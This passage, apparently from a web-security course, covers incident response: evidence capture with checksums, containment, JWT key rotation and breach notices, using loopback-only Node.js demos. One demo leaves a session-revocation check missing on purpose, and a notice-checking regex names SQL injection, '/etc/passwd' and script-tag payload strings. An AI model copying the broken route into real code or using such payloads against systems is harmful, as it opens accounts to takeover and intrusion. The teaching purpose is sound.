docker logs --timestamps api-backend &gt; /var/evidence/INC-2026-1130-01/api-backend.log 2&gt;&amp;1
docker logs --timestamps nginx-edge  &gt; /var/evidence/INC-2026-1130-01/nginx-edge.log 2&gt;&amp;1
docker diff api-backend              &gt; /var/evidence/INC-2026-1130-01/api-fs-diff.txt
<span class="tok-comment"># 2. Compute SHA-256 checksums locally</span>
sha256sum /var/evidence/INC-2026-1130-01/* &gt; /var/evidence/INC-2026-1130-01/SHA256SUMS.txt
chmod 444 /var/evidence/INC-2026-1130-01/*
<span class="tok-comment"># 3. Move the evidence + SHA256SUMS.txt OFF the compromised host (or upload to a WORM/Object Lock bucket,</span>
<span class="tok-comment">#    paste the hashes into the private incident channel, or sign SHA256SUMS.txt offline)</span>
scp -r /var/evidence/INC-2026-1130-01 analyst@clean-forensics-host:/evidence/</code></pre>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lesson:</strong> Every local server and simulation script below binds strictly to <code>127.0.0.1</code> (loopback on your own machine) and shuts down immediately in <code>finally { server.close(); }</code>. Never run attack simulations, IP-blocking experiments, or token replay tests against any live server or system you do not own or hold explicit written permission to test.</div>

<div class="callout danger"><strong>Lab simulation note:</strong> Demo 1 uses an <code>x-trusted-client-ip</code> header strictly so our local script can simulate two different IPs from <code>127.0.0.1</code>. As covered in <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Lesson 9.2</a>, never trust raw client IP headers in production — read client IP only from your trusted reverse proxy (<code>nginx</code> / Cloudflare).</div>

<p>Now let us run Demo 1 on your machine and watch three things happen in real time: (1) an attacker using a stolen session exports 250 invoice rows while a normal user reads their profile; (2) we snapshot the NDJSON logs and compute a SHA-256 digest — verifying that even a one-field IP edit breaks integrity checking once the reference hash is stored where the attacker cannot rewrite it; and (3) we apply surgical containment (IP block + account lock + <code>sessionVersion</code> bump + route kill-switch), confirming that the attacker is stopped even if they rotate IPs or hold a <em>second</em> unrevoked device session, while the normal user still gets <code>200 OK</code> on <code>/api/profile</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/01-containment-and-evidence.mjs</span>
<span class="tok-comment">// Local demo on 127.0.0.1:18594 — preserve SHA-256 evidence snapshot FIRST,</span>
<span class="tok-comment">// then apply surgical containment (block IP, lock account, flip feature kill-switch)</span>
<span class="tok-comment">// without breaking normal users on unaffected routes.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18594;

<span class="tok-comment">// Simulated in-memory application state</span>
const USERS = {
  'u-victim': { email: 'linh@labflow.demo', locked: false, sessionVersion: 1 },
  'u-normal': { email: 'minh@labflow.demo', locked: false, sessionVersion: 1 },
};

const SESSIONS = new Map([
  ['sess-victim-stolen', { userId: 'u-victim', sv: 1 }],
  ['sess-victim-second-device', { userId: 'u-victim', sv: 1 }],
  ['sess-normal-legit', { userId: 'u-normal', sv: 1 }],
]);

<span class="tok-comment">// Containment controls (toggled during incident response)</span>
const blockedIps = new Set();
const featureFlags = {
  invoiceExportEnabled: true,
};

const auditLogs = [];
let seq = 0;

function logEvent(entry) {
  const record = {
    seq: ++seq,
    ts: &#96;2026-11-30T02:14:&#36;{String(seq).padStart(2, '0')}.000Z&#96;,
    ...entry,
  };
  auditLogs.push(record);
}

function captureEvidenceSnapshot(incidentId) {
  <span class="tok-comment">// Serialize structured NDJSON logs BEFORE any restart or cleanup.</span>
  <span class="tok-comment">// In production, copy sha256 off-host (clean machine, incident channel, signed file, or WORM storage)</span>
  <span class="tok-comment">// so an attacker on the compromised server cannot edit the log and recompute the hash.</span>
  const ndjson = auditLogs.map((r) =&gt; JSON.stringify(r)).join('&#92;n') + '&#92;n';
  const sha256 = crypto.createHash('sha256').update(ndjson, 'utf8').digest('hex');
  return {
    incidentId,
    capturedAt: '2026-11-30T02:15:00.000Z',
    recordCount: auditLogs.length,
    sha256,
    firstSeq: auditLogs[0]?.seq ?? null,
    lastSeq: auditLogs[auditLogs.length - 1]?.seq ?? null,
  };
}

function verifyEvidenceIntegrity(ndjson, expectedSha256) {
  const actual = crypto.createHash('sha256').update(ndjson, 'utf8').digest('hex');
  return actual === expectedSha256;
}

const server = http.createServer((req, res) =&gt; {
  <span class="tok-comment">// LAB SIMULATION ONLY: never trust client-sent IP headers in production;</span>
  <span class="tok-comment">// extract client IP only from a trusted reverse proxy (see Lesson 9.2).</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const sessionToken = req.headers['x-session-token'] || '';
  const url = new URL(req.url, 'http://127.0.0.1');

  <span class="tok-comment">// Layer 2 containment: edge/IP block</span>
  if (blockedIps.has(clientIp)) {
    logEvent({ ip: clientIp, path: url.pathname, status: 403, reason: 'IP_BLOCKED_CONTAINMENT' });
    res.writeHead(403, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'IP_BLOCKED_CONTAINMENT' }));
  }

  <span class="tok-comment">// Layer 2 containment: route kill-switch (stop exfiltration without taking whole app down)</span>
  if (url.pathname === '/api/invoices/export' &amp;&amp; !featureFlags.invoiceExportEnabled) {
    logEvent({ ip: clientIp, path: url.pathname, status: 503, reason: 'FEATURE_DISABLED_CONTAINMENT' });
    res.writeHead(503, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'FEATURE_DISABLED_CONTAINMENT' }));
  }

  <span class="tok-comment">// Layer 1 containment: session + account lock check</span>
  const sess = SESSIONS.get(sessionToken);
  if (!sess) {
    logEvent({ ip: clientIp, path: url.pathname, status: 401, reason: 'SESSION_INVALID_OR_REVOKED' });
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'SESSION_INVALID_OR_REVOKED' }));
  }

  const user = USERS[sess.userId];
  if (!user || user.locked || sess.sv !== user.sessionVersion) {
    logEvent({
      ip: clientIp,
      userId: sess.userId,
      path: url.pathname,
      status: 401,
      reason: 'ACCOUNT_CONTAINED_OR_REVOKED',
    });
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'ACCOUNT_CONTAINED_OR_REVOKED' }));
  }

  if (url.pathname === '/api/invoices/export') {
    logEvent({ ip: clientIp, userId: sess.userId, path: url.pathname, status: 200, exportedRows: 250 });
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, exportedRows: 250 }));
  }

  if (url.pathname === '/api/profile') {
    logEvent({ ip: clientIp, userId: sess.userId, path: url.pathname, status: 200, action: 'profile_read' });
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, email: user.email }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND' }));
});

async function callApi(path, { ip, token }) {
  const res = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{path}&#96;, {
    headers: { 'x-trusted-client-ip': ip, 'x-session-token': token },
  });
  const body = await res.json();
  return { status: res.status, body };
}

async function runSimulation() {
  console.log('=== PHASE 1: Active incident BEFORE containment ===');
  const r1 = await callApi('/api/invoices/export', { ip: '198.51.100.66', token: 'sess-victim-stolen' });
  console.log('Attacker export (198.51.100.66) -&gt;', r1.status, JSON.stringify(r1.body));
  const r2 = await callApi('/api/profile', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user profile (203.0.113.20) -&gt;', r2.status, JSON.stringify(r2.body));

  console.log('&#92;n=== PHASE 2: Preserve evidence snapshot BEFORE changing state ===');
  const rawBundle = auditLogs.map((r) =&gt; JSON.stringify(r)).join('&#92;n') + '&#92;n';
  const snapshot = captureEvidenceSnapshot('INC-2026-1130-01');
  console.log('Snapshot manifest:', JSON.stringify(snapshot));
  console.log('Integrity check (untampered):', verifyEvidenceIntegrity(rawBundle, snapshot.sha256));
  const tamperedBundle = rawBundle.replace('198.51.100.66', '127.0.0.1');
  console.log('Integrity check (if attacker edits IP):', verifyEvidenceIntegrity(tamperedBundle, snapshot.sha256));

  console.log('&#92;n=== PHASE 3: Apply surgical containment (no blind restart) ===');
  blockedIps.add('198.51.100.66');
  USERS['u-victim'].locked = true;
  USERS['u-victim'].sessionVersion += 1;
  SESSIONS.delete('sess-victim-stolen');
  featureFlags.invoiceExportEnabled = false;
  console.log('Containment applied: ipBlocked=198.51.100.66, userLocked=u-victim, invoiceExportEnabled=false');

  console.log('&#92;n=== PHASE 4: Verify AFTER containment ===');
  const a1 = await callApi('/api/invoices/export', { ip: '198.51.100.66', token: 'sess-victim-stolen' });
  console.log('Attacker same IP -&gt;', a1.status, JSON.stringify(a1.body));
  const a2 = await callApi('/api/profile', { ip: '198.51.100.99', token: 'sess-victim-stolen' });
  console.log('Attacker rotates IP with stolen session -&gt;', a2.status, JSON.stringify(a2.body));
  const a2b = await callApi('/api/profile', { ip: '198.51.100.99', token: 'sess-victim-second-device' });
  console.log('Attacker tries second unrevoked device session -&gt;', a2b.status, JSON.stringify(a2b.body));
  const a3 = await callApi('/api/invoices/export', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user on paused export route -&gt;', a3.status, JSON.stringify(a3.body));
  const a4 = await callApi('/api/profile', { ip: '203.0.113.20', token: 'sess-normal-legit' });
  console.log('Normal user on healthy profile route -&gt;', a4.status, JSON.stringify(a4.body));
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== PHASE 1: Active incident BEFORE containment ===
Attacker export (198.51.100.66) -&gt; 200 {"ok":true,"exportedRows":250}
Normal user profile (203.0.113.20) -&gt; 200 {"ok":true,"email":"minh@labflow.demo"}

=== PHASE 2: Preserve evidence snapshot BEFORE changing state ===
Snapshot manifest: {"incidentId":"INC-2026-1130-01","capturedAt":"2026-11-30T02:15:00.000Z","recordCount":2,"sha256":"ee922b7a0002b874ff764925853427acff146969ccdb67884e8f0e787cea0b82","firstSeq":1,"lastSeq":2}
Integrity check (untampered): true
Integrity check (if attacker edits IP): false

=== PHASE 3: Apply surgical containment (no blind restart) ===
Containment applied: ipBlocked=198.51.100.66, userLocked=u-victim, invoiceExportEnabled=false

=== PHASE 4: Verify AFTER containment ===
Attacker same IP -&gt; 403 {"error":"IP_BLOCKED_CONTAINMENT"}
Attacker rotates IP with stolen session -&gt; 401 {"error":"SESSION_INVALID_OR_REVOKED"}
Attacker tries second unrevoked device session -&gt; 401 {"error":"ACCOUNT_CONTAINED_OR_REVOKED"}
Normal user on paused export route -&gt; 503 {"error":"FEATURE_DISABLED_CONTAINMENT"}
Normal user on healthy profile route -&gt; 200 {"ok":true,"email":"minh@labflow.demo"}</div>

<p>Read the five <code>Attacker</code> / <code>Normal user</code> lines in <code>PHASE 4</code> closely: even though our cleanup only deleted <code>sess-victim-stolen</code> and the attacker switched to a fresh IP (<code>198.51.100.99</code>) with a <em>second</em> device session (<code>sess-victim-second-device</code>), locking the account and bumping <code>sessionVersion</code> still returned <code>401 ACCOUNT_CONTAINED_OR_REVOKED</code>. Meanwhile, normal user <code>minh@labflow.demo</code> kept using <code>/api/profile</code> with zero downtime.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — panicking and running <code>docker compose down -v</code> or rebooting the VPS first.</strong> Destroying a container before capturing <code>docker logs</code>, <code>docker diff</code>, and active connection lists erases the exact evidence showing how the attacker got in and which users' data was touched. Worse, if you pass <code>-v</code> you may even wipe local volumes, while leaked API keys, weak passwords, and vulnerable routes remain wide open the second the container restarts. Always follow the rule: <strong>Snapshot &rarr; Contain &rarr; Rotate &amp; Patch &rarr; Recover.</strong></p></div>

<h3>4. Key rotation and session revocation: why editing .env is not enough (Demo 2)</h3>
<p>Think of <strong>key rotation</strong> like <strong>changing locks after losing your house keys</strong>. If you only change the front-door deadbolt (your PostgreSQL password) while forgetting the garage keypad (your Cloudflare R2 / Stripe API key) and forgetting to escort out the person already sitting inside the living room (active JWTs and 30-day refresh tokens), the intruder is still inside your house.</p>
<p>In backend engineering, you must master <strong>two distinct rotation modes</strong> and know when to use each:</p>
<ul>
<li><strong>Zero-downtime dual-key rotation (using <code>kid</code> — Key ID):</strong> Used for routine scheduled rotation or preventative rotation when <em>no leak is confirmed</em>. Every signed token includes a small non-secret Key ID in its header (e.g., <code>kid: "k1"</code> or <code>kid: "k2"</code>). Step 1: deploy the new key <code>k2</code> into your verifier key ring alongside <code>k1</code>. Step 2: switch signing to <code>k2</code> so all new logins get <code>k2</code> tokens, while existing <code>k1</code> tokens remain valid until they naturally expire. Step 3: once the maximum token lifetime passes, delete <code>k1</code>. Users experience zero forced logouts.</li>
<li><strong>Emergency revocation (when a key or session IS suspected leaked):</strong> Never wait for a grace window when an attacker may hold <code>k1</code>! Immediately remove <code>k1</code> from the verifier key ring (or increment <code>sessionVersion</code> in PostgreSQL/Redis for affected accounts, or wipe all refresh tokens). Yes, legitimate users are logged out once and must sign in again — a 10-second inconvenience is infinitely cheaper than letting an attacker mint admin tokens for the next 24 hours.</li>
</ul>

<p>When a serious leak occurs (such as pushing <code>.env</code> to GitHub — see <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a> — or discovering a compromised VPS), rotate secrets systematically in priority order using a pre-written <strong>Secret Inventory</strong>:</p>
<table>
<thead>
<tr><th>Priority</th><th>Secret Category</th><th>What to rotate &amp; verify</th></tr>
</thead>
<tbody>
<tr><td>1 (Immediate)</td><td>Auth &amp; Session Signing</td><td>Rotate <code>JWT_SECRET</code> / <code>COOKIE_SECRET</code>, drop leaked <code>kid</code>, bump <code>sessionVersion</code> or clear Redis sessions, revoke all refresh tokens.</td></tr>
<tr><td>2 (Immediate)</td><td>Database &amp; Cache</td><td>Create a new PostgreSQL role/password (or alter password), update <code>DATABASE_URL</code>, rotate Redis <code>requirepass</code>, restart app containers, terminate old DB connections (<code>pg_terminate_backend</code>).</td></tr>
<tr><td>3 (Within 15 min)</td><td>Cloud, Storage &amp; Payment APIs</td><td>Rotate Cloudflare R2 / AWS S3 keys, Stripe / VNPay / MoMo keys, SMTP/email API keys (Resend/SendGrid), and webhook signing secrets.</td></tr>
<tr><td>4 (Within 30 min)</td><td>Git, CI/CD &amp; SSH</td><td>Revoke GitHub Personal Access Tokens (PAT), SSH deploy keys, VPS <code>~/.ssh/authorized_keys</code> entries you do not recognize, and GitHub Actions secrets (<a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Lesson 7.3</a>).</td></tr>
<tr><td>5 (Within 1 hour)</td><td>Admin Accounts &amp; OAuth</td><td>Reset passwords + rotate MFA recovery codes on Cloudflare DNS, VPS provider, GitHub org, and OAuth client secrets (Google/GitHub login).</td></tr>
</tbody>
</table>

<p>Quick JavaScript / <code>node:crypto</code> note before reading Demo 2: <code>Buffer.from(str, 'base64url')</code> encodes/decodes URL-safe Base64 used in JWTs; <code>crypto.createHmac('sha256', secret).update(data).digest()</code> computes an HMAC-SHA256 signature; and <code>crypto.timingSafeEqual(actual, expected)</code> compares signatures in constant time so response timing cannot leak secret bytes (always check <code>actual.length === expected.length</code> first, otherwise <code>timingSafeEqual</code> throws a <code>RangeError</code>).</p>
<p>Demo 2 runs a real local server on <code>127.0.0.1:18595</code> reproducing the exact broken-revocation bug from the real student incident (<code>/api/broken/me</code> ignores <code>sessionVersion</code>), verifying the fix (<code>/api/safe/me</code> returns <code>401 SESSION_REVOKED</code>), demonstrating smooth dual-key rotation (<code>k1 &rarr; k2</code>), and finally executing emergency key revocation when <code>k1</code> leaks:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/02-key-rotation-and-revocation.mjs</span>
<span class="tok-comment">// Local demo on 127.0.0.1:18595 — compare broken vs safe sessionVersion revocation,</span>
<span class="tok-comment">// zero-downtime dual-key rotation (kid: k1 -&gt; k2), and emergency key revocation.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT = 18595;

<span class="tok-comment">// Key ring: activeKid signs new tokens; verifyKeys accepts valid active/transition keys</span>
let activeKid = 'k1';
const verifyKeys = new Map([
  ['k1', 'demo-signing-secret-k1-initial-9f3a'],
]);

<span class="tok-comment">// Simulated database user table</span>
const DB_USERS = {
  'u-101': { email: 'an@labflow.demo', sessionVersion: 1 },
  'u-102': { email: 'binh@labflow.demo', sessionVersion: 1 },
};

function b64urlEncode(obj) {
  return Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
}

function b64urlDecode(str) {
  return JSON.parse(Buffer.from(str, 'base64url').toString('utf8'));
}

function signToken(payload, kid = activeKid) {
  const secret = verifyKeys.get(kid);
  if (!secret) throw new Error(&#96;Unknown signing key: &#36;{kid}&#96;);
  const headerPart = b64urlEncode({ alg: 'HS256', typ: 'JWT', kid });
  const payloadPart = b64urlEncode(payload);
  const data = &#96;&#36;{headerPart}.&#36;{payloadPart}&#96;;
  const sig = crypto.createHmac('sha256', secret).update(data).digest('base64url');
  return &#96;&#36;{data}.&#36;{sig}&#96;;
}

function verifyToken(token) {
  const parts = String(token || '').split('.');
  if (parts.length !== 3) return { ok: false, error: 'MALFORMED_TOKEN' };
  const [headerPart, payloadPart, sigPart] = parts;

  let header;
  let payload;
  try {
    header = b64urlDecode(headerPart);
    payload = b64urlDecode(payloadPart);
  } catch {
    return { ok: false, error: 'INVALID_JSON' };
  }

  if (header.alg !== 'HS256') return { ok: false, error: 'UNSUPPORTED_ALG' };
  const secret = verifyKeys.get(header.kid);
  if (!secret) return { ok: false, error: 'KEY_REVOKED_OR_UNKNOWN' };

  const expected = crypto.createHmac('sha256', secret).update(&#96;&#36;{headerPart}.&#36;{payloadPart}&#96;).digest();
  const actual = Buffer.from(sigPart, 'base64url');
  if (actual.length !== expected.length || !crypto.timingSafeEqual(actual, expected)) {
    return { ok: false, error: 'BAD_SIGNATURE' };
  }

  return { ok: true, header, payload };
}

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1');
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';

  const verified = verifyToken(token);
  if (!verified.ok) {
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: verified.error }));
  }

  const user = DB_USERS[verified.payload.sub];
  if (!user) {
    res.writeHead(401, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ error: 'USER_NOT_FOUND' }));
  }

  <span class="tok-comment">// VULNERABLE: forgets to compare payload.sv with DB_USERS[sub].sessionVersion</span>
  if (url.pathname === '/api/broken/me') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      mode: 'BROKEN',
      email: user.email,
      tokenSv: verified.payload.sv,
      dbSv: user.sessionVersion,
      kid: verified.header.kid,
    }));
  }

  <span class="tok-comment">// SAFE: enforces sessionVersion check on every authenticated request</span>
  if (url.pathname === '/api/safe/me') {
    if (verified.payload.sv !== user.sessionVersion) {
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({
        error: 'SESSION_REVOKED',
        tokenSv: verified.payload.sv,
        dbSv: user.sessionVersion,
      }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({
      mode: 'SAFE',
      email: user.email,
      tokenSv: verified.payload.sv,
      kid: verified.header.kid,
    }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND' }));
});

async function callMe(path, token) {
  const res = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{path}&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  return { status: res.status, body: await res.json() };
}

async function runSimulation() {
  const stolenTokenU101 = signToken({ sub: 'u-101', sv: 1 }, 'k1');
  const existingTokenU102 = signToken({ sub: 'u-102', sv: 1 }, 'k1');

  console.log('=== STAGE 1: User u-101 changes password (sessionVersion 1 -&gt; 2) ===');
  DB_USERS['u-101'].sessionVersion = 2;
  const freshTokenU101 = signToken({ sub: 'u-101', sv: 2 }, 'k1');

  const brokenRes = await callMe('/api/broken/me', stolenTokenU101);
  console.log('BROKEN route with stolen sv=1 token -&gt;', brokenRes.status, JSON.stringify(brokenRes.body));

  const safeStolen = await callMe('/api/safe/me', stolenTokenU101);
  console.log('SAFE route with stolen sv=1 token   -&gt;', safeStolen.status, JSON.stringify(safeStolen.body));

  const safeFresh = await callMe('/api/safe/me', freshTokenU101);
  console.log('SAFE route with fresh sv=2 token    -&gt;', safeFresh.status, JSON.stringify(safeFresh.body));

  console.log('&#92;n=== STAGE 2: Planned zero-downtime dual-key rotation (add k2, keep k1) ===');
  verifyKeys.set('k2', 'demo-signing-secret-k2-rotated-7c1e');
  activeKid = 'k2';
  const newK2TokenU101 = signToken({ sub: 'u-101', sv: 2 }, activeKid);

  const dualOld = await callMe('/api/safe/me', existingTokenU102);
  console.log('Existing user (k1) during transition -&gt;', dualOld.status, JSON.stringify(dualOld.body));

  const dualNew = await callMe('/api/safe/me', newK2TokenU101);
  console.log('New login (k2) during transition     -&gt;', dualNew.status, JSON.stringify(dualNew.body));

  console.log('&#92;n=== STAGE 3: Emergency revocation (k1 leaked -&gt; drop k1 immediately) ===');
  verifyKeys.delete('k1');

  const afterDropOld = await callMe('/api/safe/me', existingTokenU102);
  console.log('Token signed with leaked k1          -&gt;', afterDropOld.status, JSON.stringify(afterDropOld.body));

  const afterDropNew = await callMe('/api/safe/me', newK2TokenU101);
  console.log('Token signed with clean k2           -&gt;', afterDropNew.status, JSON.stringify(afterDropNew.body));
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    await runSimulation();
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== STAGE 1: User u-101 changes password (sessionVersion 1 -&gt; 2) ===
BROKEN route with stolen sv=1 token -&gt; 200 {"mode":"BROKEN","email":"an@labflow.demo","tokenSv":1,"dbSv":2,"kid":"k1"}
SAFE route with stolen sv=1 token   -&gt; 401 {"error":"SESSION_REVOKED","tokenSv":1,"dbSv":2}
SAFE route with fresh sv=2 token    -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k1"}

=== STAGE 2: Planned zero-downtime dual-key rotation (add k2, keep k1) ===
Existing user (k1) during transition -&gt; 200 {"mode":"SAFE","email":"binh@labflow.demo","tokenSv":1,"kid":"k1"}
New login (k2) during transition     -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k2"}

=== STAGE 3: Emergency revocation (k1 leaked -&gt; drop k1 immediately) ===
Token signed with leaked k1          -&gt; 401 {"error":"KEY_REVOKED_OR_UNKNOWN"}
Token signed with clean k2           -&gt; 200 {"mode":"SAFE","email":"an@labflow.demo","tokenSv":2,"kid":"k2"}</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — editing <code>.env</code> or rotating a secret on GitHub/VPS without verifying that running processes actually picked up the new value (and that old credentials are dead).</strong> Two classic failures happen here: (1) Node.js reads <code>process.env</code> at startup, so editing <code>.env</code> on disk does nothing until you recreate/restart the container (<code>docker compose up -d --force-recreate</code>) — and if a key was baked into a Next.js bundle via <code>NEXT_PUBLIC_*</code> (<a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>), even a restart will not replace it; (2) changing a PostgreSQL user password does <em>not</em> drop already-open TCP connections until you terminate them or restart pooled clients. Always test that the <strong>old</strong> key fails (<code>401</code>/<code>403</code>) before declaring rotation complete!</p></div>

<h3>5. Incident communication and notification: who to tell, when, and what to say without making things worse (Demo 3)</h3>
<p>Think of incident communication like <strong>a building manager handling a power outage or electrical fire in an apartment block</strong>. If they stay completely silent, residents panic and rumours explode on social media. If they get on the loudspeaker and read out the master keycode to the electrical room, they invite burglars in. Good communication tells the right audience the verified facts at the right time: <em>what happened, who is affected, what is NOT affected, what you already did, and what they should do right now</em>.</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Internal War Room (0–15 min)</div><div class="lz-nsub">Move to a dedicated private incident channel (never a public chat). Appoint one <strong>Incident Commander</strong> and one note-taker (<strong>Scribe</strong>) recording every action in UTC timestamps.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Product Owner / Management / B2B Clients (within 1 hour for SEV-1)</div><div class="lz-nsub">Send a crisp 3-line status update: confirmed impact so far, containment status, and the next guaranteed update time (e.g., every 30 or 60 minutes) so executives do not interrupt the engineers every five minutes.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Affected Users (as soon as scope is verified)</div><div class="lz-nsub">Notify only once you have confirmed facts and stopped active leakage. State plainly which fields were exposed (e.g., email/phone), which were not (e.g., hashed passwords, payment cards), what actions you took, and concrete steps users should take (re-login, enable MFA, watch for phishing).</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Legal &amp; Regulatory Obligations</div><div class="lz-nsub">Personal-data breaches carry strict legal notification windows — for example, <strong>EU GDPR Article 33</strong> sets a <strong>72-hour</strong> deadline to notify the supervisory authority after becoming aware of a personal-data breach. In Vietnam, <strong>Article 23 of the Personal Data Protection Law 91/2025/QH15</strong> (in force from 1 January 2026) requires notifying the specialised data-protection authority no later than <strong>72 hours after the violation is detected</strong>, when it may harm national security, public order, or people's life, health, honour or property. A processor must promptly tell the controller, and Decree 356/2025/ND-CP gives the details. Never guess legal timelines on your own; escalate to your company's legal/privacy owner early (read more in <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>).</div></div></div>
</div>

<p><strong>Four things that must NEVER appear in a public or user-facing notice:</strong></p>
<ul>
<li><strong>Internal secrets, hostnames, stack traces, or raw exploit payloads:</strong> Never paste <code>10.0.1.24</code>, <code>postgres://</code> strings, JWTs, or working SQLi/XSS payloads into a status page — other attackers read status pages too.</li>
<li><strong>Unverified absolute promises:</strong> Never write <em>"We are 100% certain no data was accessed"</em> before finishing log analysis. Saying <em>"Based on logs reviewed up to 03:00 UTC, we have found no evidence of access to X; our investigation continues"</em> is honest and does not force an embarrassing retraction later.</li>
<li><strong>Blaming a specific engineer or the victim:</strong> Publicly blaming an intern or a user destroys internal psychological safety and signals poor engineering maturity.</li>
<li><strong>Vague euphemisms that hide action items:</strong> Calling a confirmed leak of emails and phone numbers "a minor technical glitch" while failing to warn users about phishing puts users directly in harm's way.</li>
</ul>

<p>Demo 3 runs an offline incident triage &amp; communication guardrail script: it classifies two real-world scenarios (<code>SEV-1</code> confirmed data export vs. <code>SEV-3</code> harmless bot scan), computes required audiences, catches four dangerous mistakes in a bad draft, and approves a clean user advisory:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/03-incident-triage-and-comms.mjs</span>
<span class="tok-comment">// Offline incident severity classifier, notification router, and public-notice leak guard.</span>

function classifyIncident(facts) {
  if (facts.dataExfiltrated || facts.activeRootOrDbAccess) {
    return {
      severity: 'SEV-1',
      commanderRequired: true,
      internalWarRoomMinutes: 15,
      userNotificationRequired: facts.affectedUsers &gt; 0,
      legalAndPrivacyReview: facts.piiExposed,
      regulatoryReference: facts.piiExposed
        ? 'Check applicable personal-data breach deadlines (e.g., 72h benchmark under EU GDPR Art. 33 / local privacy law)'
        : 'None',
    };
  }
  if (facts.confirmedVulnExploited || facts.secretLeaked) {
    return {
      severity: 'SEV-2',
      commanderRequired: true,
      internalWarRoomMinutes: 30,
      userNotificationRequired: facts.affectedUsers &gt; 0 &amp;&amp; facts.piiExposed,
      legalAndPrivacyReview: facts.piiExposed,
      regulatoryReference: facts.piiExposed ? 'Assess scope with legal/privacy owner' : 'None',
    };
  }
  return {
    severity: 'SEV-3',
    commanderRequired: false,
    internalWarRoomMinutes: 0,
    userNotificationRequired: false,
    legalAndPrivacyReview: false,
    regulatoryReference: 'Log in daily security digest',
  };
}

<span class="tok-comment">// Guardrail against common public-notice mistakes before sending an email or status post</span>
const UNSAFE_NOTICE_PATTERNS = [
  { rule: 'INTERNAL_HOST_OR_SECRET', re: /(postgres:&#92;/&#92;/|redis:&#92;/&#92;/|sk_live_|eyJ[A-Za-z0-9_-]+&#92;.|10&#92;.&#92;d+&#92;.&#92;d+&#92;.&#92;d+)/i },
  { rule: 'UNVERIFIED_ABSOLUTE_CLAIM', re: /(100%&#92;s*(safe|secure|sure)|guaranteed no data)/i },
  { rule: 'INDIVIDUAL_BLAME', re: /(fault of (junior|intern|dev)|fired the engineer)/i },
  { rule: 'RAW_EXPLOIT_PAYLOAD', re: /(UNION&#92;s+SELECT|&#92;/etc&#92;/passwd|&lt;script&gt;)/i },
];

function validatePublicDraft(text) {
  const violations = [];
  for (const check of UNSAFE_NOTICE_PATTERNS) {
    if (check.re.test(text)) {
      violations.push(check.rule);
    }
  }
  return { approved: violations.length === 0, violations };
}

function buildUserNotice(facts) {
  return [
    &#96;Subject: Security Notice — Unauthorized access to &#36;{facts.exposedFields.join(', ')}&#96;,
    &#96;What happened: Between &#36;{facts.windowUtc}, an unauthorized party used a compromised session to access an export endpoint.&#96;,
    &#96;Affected scope: &#36;{facts.affectedUsers} accounts (&#36;{facts.exposedFields.join(', ')}). NOT affected: &#36;{facts.unaffectedFields.join(', ')}.&#96;,
    &#96;What we did: Blocked the source, revoked active sessions, rotated signing keys, and paused the endpoint pending patch verification.&#96;,
    &#96;What you should do: Sign in again, enable MFA if not active, and change your password elsewhere if reused.&#96;,
    &#96;Contact: security@labflow.demo (Reference: &#36;{facts.incidentId})&#96;,
  ].join('&#92;n');
}

const scenarios = [
  {
    incidentId: 'INC-2026-1130-01',
    title: 'Compromised session exported 42 user records',
    dataExfiltrated: true,
    activeRootOrDbAccess: false,
    confirmedVulnExploited: true,
    secretLeaked: true,
    piiExposed: true,
    affectedUsers: 42,
